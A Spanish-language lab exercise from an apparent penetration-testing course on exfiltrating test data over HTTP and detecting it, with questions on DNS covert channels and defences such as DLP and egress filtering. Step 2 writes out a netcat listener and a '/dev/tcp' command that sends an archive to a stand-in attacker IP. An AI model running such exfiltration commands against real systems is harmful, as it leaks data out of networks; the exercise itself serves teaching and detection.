# 🏋️ Ejercicio 03: Exfiltración y su detección

**Tiempo:** 50 min · **Blanco:** VM de laboratorio con datos de prueba

> ⚖️ Exfiltra solo **datos de prueba** que tú creaste, nunca datos reales.

---

## 🎯 Objetivo

Exfiltrar una muestra por distintos canales y entender su detección.

## Paso 1: Prepara datos de prueba

```bash
mkdir /tmp/datos_prueba
echo "cliente_demo,1234,ejemplo" > /tmp/datos_prueba/clientes.csv
tar czf /tmp/muestra.tgz /tmp/datos_prueba
```

**Responde:**
- ¿Por qué usas datos de prueba y no reales?

## Paso 2: Exfiltra por HTTP

```bash
# Kali (receptor)
nc -lvnp 8080 > recibido.tgz
# objetivo
cat /tmp/muestra.tgz > /dev/tcp/TU_IP/8080
```

**Responde:**
- ¿Llegó el archivo? ¿Qué vería un defensor en el tráfico?

## Paso 3: Observa la detección

Mira el tráfico (en tu Kali) con `tcpdump` o Wireshark mientras exfiltras.

**Responde:**
- ¿Qué indicadores delatan la exfiltración (destino raro, volumen, horario)?

## Paso 4: Canal encubierto (concepto)

Investiga la exfiltración por **DNS** (sin ejecutarla a fondo).

**Responde:**
- ¿Por qué el DNS es un canal difícil de bloquear? ¿Cómo lo detecta un defensor?

## Paso 5: Defensa

**Responde:**
- ¿Qué controles (DLP, egress filtering, monitorización DNS) frenan la exfiltración?

---

## ✅ Al terminar

- [ ] Exfiltré datos de prueba por HTTP
- [ ] Observé su huella en el tráfico
- [ ] Entiendo canales encubiertos y su defensa

[← Pivoting](02-pivoting.md) · [Siguiente: Cadena y limpieza →](04-cadena-limpieza.md)